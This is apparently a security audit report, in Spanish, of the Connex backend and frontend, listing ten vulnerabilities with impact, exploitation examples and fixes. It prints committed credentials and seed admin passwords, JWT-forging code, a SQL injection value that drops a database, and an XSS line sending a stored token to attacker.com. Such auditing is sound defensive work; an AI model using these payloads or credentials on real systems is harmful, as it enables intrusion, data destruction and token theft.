# AUDITORÍA DE SEGURIDAD — CONNEX

> Fecha de auditoría: 2026-05-31
> Estado del proyecto: Fase 1 — Estabilización

---

## RESUMEN GENERAL

Se identificaron **10 vulnerabilidades** reales y presentes en el código fuente. Tres son críticas y requieren atención inmediata antes de cualquier demo o despliegue. Dos de ellas ya expusieron credenciales en el historial de Git.

---

## CLASIFICACIÓN POR SEVERIDAD

| Severidad | Cantidad |
|-----------|----------|
| CRÍTICA   | 3        |
| ALTA      | 4        |
| MEDIA     | 3        |

---

## VULNERABILIDADES CRÍTICAS

### SEC-01 — `backend/.env`
**Credenciales reales versionadas en Git**

El archivo `.env` está commiteado en el repositorio con credenciales en texto plano:

```
JWT_SECRET=supersecret_dev_key
MSSQL_SERVER=JoseMsD21
MSSQL_USER=connex_user
MSSQL_PASSWORD=ConnexDev2024!
```

**Impacto real:** Cualquier persona con acceso al repo (ahora o en el historial) puede:
- Forjar tokens JWT válidos con cualquier rol usando `JWT_SECRET`
- Conectarse directamente a SQL Server con `connex_user` / `ConnexDev2024!`
- Acceder al servidor cuyo nombre de red es `JoseMsD21`

**Cómo se explota:**
```javascript
const jwt = require('jsonwebtoken');
const token = jwt.sign(
  { sub: 'any-id', email: 'admin@connex.io', role: 'admin' },
  'supersecret_dev_key',
  { expiresIn: '7d' }
);
// Este token es válido en producción si las credenciales no cambian
```

**Solución:**
1. Agregar `.env` a `.gitignore` inmediatamente
2. Cambiar `JWT_SECRET`, `MSSQL_PASSWORD` y todos los valores comprometidos
3. Usar `BFG Repo-Cleaner` para eliminar el archivo del historial de Git
4. Usar `.env.example` para mostrar la estructura sin valores reales

---

### SEC-02 — `backend/src/db/initDb.js:11`
**SQL Injection en creación de base de datos**

El nombre de la base de datos se concatena directamente en la query SQL:

```javascript
// VULNERABLE
const checkDb = `SELECT * FROM sys.databases WHERE name = '${dbName}'`;
const result = await masterPool.request().query(checkDb);
```

**Impacto real:** Si `process.env.MSSQL_DATABASE` contiene caracteres especiales, se ejecuta SQL arbitrario en el servidor `master`.

**Cómo se explota:**
```bash
MSSQL_DATABASE="connex'; DROP DATABASE connex_dev; --" node src/db/initDb.js
```

**Solución:**
```javascript
const result = await masterPool.request()
  .input('dbName', mssql.NVarChar(128), dbName)
  .query(`SELECT * FROM sys.databases WHERE name = @dbName`);
```

---

### SEC-03 — `backend/src/middleware/auth.js:7` + `backend/src/controllers/authController.js:15`
**FALLBACK_SECRET hardcodeado y público**

Si `JWT_SECRET` no está definido como variable de entorno, el sistema usa un secreto conocido:

```javascript
const FALLBACK_SECRET = 'dev_key_only_for_development';
const secret = JWT_SECRET || FALLBACK_SECRET; // nunca lanza error
```

**Impacto real:** Cualquier persona que lea el código puede forjar JWTs válidos con rol `admin` si el servidor corre sin `JWT_SECRET` configurado.

**Cómo se explota:**
```javascript
jwt.sign(
  { sub: 'atacante', email: 'hack@test.com', role: 'admin' },
  'dev_key_only_for_development',
  { expiresIn: '7d' }
);
```

**Solución:** Eliminar `FALLBACK_SECRET` completamente. Lanzar error en startup si `JWT_SECRET` no está definido, incluso en desarrollo:
```javascript
if (!process.env.JWT_SECRET) {
  throw new Error('JWT_SECRET environment variable is required');
}
```

---

## VULNERABILIDADES ALTAS

### SEC-04 — `backend/src/db/seed.js:29-87`
**Contraseñas de usuarios hardcodeadas en código fuente**

```javascript
const SEED_USERS = [
  { passwordFallback: 'AdminConnex2025++', email: 'admin@connex.io' },
  { passwordFallback: 'SubAdminConnex2025++', email: 'subadmin@connex.io' },
  { passwordFallback: 'DemoConnex2025++', email: 'demo@connex.io' },
  // ...
];
```

**Impacto real:** Si las variables de entorno `SEED_*_PASSWORD` no están configuradas, cualquiera que lea el código puede hacer login como administrador.

**Cómo se explota:**
```bash
curl -X POST http://localhost:4000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@connex.io","password":"AdminConnex2025++"}'
```

**Solución:** Eliminar los `passwordFallback`. En su lugar, requerir las variables de entorno o generar contraseñas aleatorias en el primer arranque:
```javascript
const getPassword = (envKey) => {
  const pwd = process.env[envKey];
  if (!pwd) throw new Error(`${envKey} environment variable is required for seeding`);
  return pwd;
};
```

---

### SEC-05 — `backend/src/controllers/whatsappController.js:46`
**Riesgo de exposición del accessToken de WhatsApp**

Aunque el servicio intenta omitir `accessToken` en la respuesta:
```javascript
const { accessToken, ...safeConfig } = row;
return safeConfig;
```

Si hay un error en el flujo o si se usa `getFullConfig()` sin filtrar, el token se expone. Un atacante autenticado obtendría acceso a la API de Meta con ese token.

**Impacto real:** Con el `accessToken` de WhatsApp Business se pueden enviar mensajes, leer conversaciones y modificar webhooks en nombre del negocio.

**Solución:** Garantizar el filtrado en el controller, no solo en el service:
```javascript
exports.getConfig = async (request, reply) => {
  const config = await whatsappService.fetchChannelConfig();
  const { accessToken: _omit, ...safe } = config;
  sendSuccess(reply, { config: safe }, 200);
};
```

---

### SEC-06 — `backend/src/routes/whatsappRoutes.js:12-13`
**Webhook de WhatsApp sin verificación de firma HMAC**

El endpoint POST `/api/whatsapp/webhook` responde `200` inmediatamente sin verificar la firma criptográfica de Meta:

```javascript
fastify.post('/webhook', receiveWebhook); // sin signature check
```

**Impacto real:** Cualquiera puede enviar un POST y crear conversaciones o mensajes falsos en el sistema.

**Cómo se explota:**
```bash
curl -X POST http://localhost:4000/api/whatsapp/webhook \
  -H "Content-Type: application/json" \
  -d '{"object":"whatsapp_business_account","entry":[...]}'
# Crea una conversación falsa en el sistema
```

**Solución:**
```javascript
const verifyWhatsAppSignature = (rawBody, signature, appSecret) => {
  const expected = crypto
    .createHmac('sha256', appSecret)
    .update(rawBody)
    .digest('hex');
  return `sha256=${expected}` === signature;
};
```

---

### SEC-07 — `backend/src/routes/telegramRoutes.js:11`
**Webhook de Telegram con validación condicional — salta si no está configurado**

La validación del `secretToken` se ejecuta solo si el campo existe en la config:
```javascript
if (config.secretToken) { // si es undefined, se salta toda la validación
  const incomingSecret = request.headers[TELEGRAM_SECRET_HEADER];
  if (incomingSecret !== config.secretToken) { return; }
}
```

Además, el `200` se envía antes de validar (race condition potencial).

**Impacto real:** Si el bot de Telegram se configuró sin `secretToken`, cualquiera puede inyectar updates falsos.

**Solución:** Hacer la validación obligatoria y antes de responder:
```javascript
exports.receiveWebhook = async (request, reply) => {
  const config = await telegramService.getFullConfig();
  if (!config.secretToken || request.headers[TELEGRAM_SECRET_HEADER] !== config.secretToken) {
    return reply.status(403).send({ error: 'Forbidden' });
  }
  reply.status(200).send({ status: 'ok' });
  // ... procesar
};
```

---

## VULNERABILIDADES MEDIAS

### SEC-08 — `frontend/src/services/api.js:22`
**JWT almacenado en `localStorage` — vulnerable a XSS**

```javascript
const token = localStorage.getItem('connex_token');
```

`localStorage` es accesible desde cualquier script JavaScript de la página. Si hay un XSS (contenido de mensajes sin sanitizar, dependencia comprometida, etc.), el token puede ser robado.

**Cómo se explota:**
```javascript
// Script inyectado via XSS en un mensaje de chat
fetch('https://attacker.com/?t=' + localStorage.getItem('connex_token'));
```

**Solución recomendada:** Migrar a cookies `HttpOnly` en una iteración futura:
```
Set-Cookie: connex_token=...; HttpOnly; Secure; SameSite=Strict
```
**Solución temporal:** Usar `sessionStorage` — se elimina al cerrar la pestaña.

---

### SEC-09 — `frontend/src/components/Login.jsx:55`
**Token no se valida por expiración al leerlo**

```javascript
const token = localStorage.getItem('connex_token');
if (!token) { setError(...); return; }
setIsAuthenticated(true); // no verifica si el token expiró
```

**Impacto:** UX confusa — el usuario parece autenticado localmente pero recibe `401` en la primera llamada a la API.

**Solución:**
```javascript
const isTokenValid = (token) => {
  try {
    const payload = JSON.parse(atob(token.split('.')[1]));
    return payload.exp * 1000 > Date.now();
  } catch {
    return false;
  }
};
if (!token || !isTokenValid(token)) {
  localStorage.removeItem('connex_token');
  setError('Sesión expirada. Por favor, vuelve a ingresar.');
  return;
}
```

---

### SEC-10 — `backend/src/middleware/errorHandler.js:6`
**Stack traces completos en logs de producción**

```javascript
console.error(`[${new Date().toISOString()}] Error:`, {
  statusCode, message, path: request.url
});
```

En producción, si los logs se almacenan o son accesibles, revelan rutas internas, versiones de librerías y estructura del código.

**Solución:**
```javascript
const errorId = uuidv4();
console.error(`[${errorId}]`, { statusCode, stack: error.stack, path: request.url });
reply.status(statusCode).send({
  success: false,
  error: statusCode >= 500 ? 'Error interno del servidor' : message,
  errorId
});
```

---

## ORDEN DE ATENCIÓN

```
🔴 URGENTE AHORA (ya están comprometidos):
   1. SEC-01 — Agregar .env a .gitignore y rotar TODAS las credenciales
              Limpiar historial de Git con BFG Repo-Cleaner
   2. SEC-03 — Eliminar FALLBACK_SECRET — lanzar error si JWT_SECRET no existe
   3. SEC-02 — Parametrizar query SQL en initDb.js (evitar SQL Injection)

🟠 ESTA SEMANA (previenen ataques en staging/producción):
   4. SEC-04 — Eliminar contraseñas hardcodeadas del seed
   5. SEC-06 — Implementar verificación HMAC en webhook de WhatsApp
   6. SEC-07 — Hacer validación de secretToken obligatoria en webhook de Telegram
   7. SEC-05 — Garantizar filtrado de accessToken en controller (no solo en service)

🟡 PRÓXIMAS 2 SEMANAS (hardening):
   8. SEC-10 — Implementar errorId en respuestas de error + ocultar stack en producción
   9. SEC-09 — Validar expiración del JWT al leerlo en Login.jsx

🟢 CUANDO SE IMPLEMENTE AUTENTICACIÓN AVANZADA:
   10. SEC-08 — Migrar token de localStorage a cookies HttpOnly
               Implementar refresh token con access token de 15 minutos
```
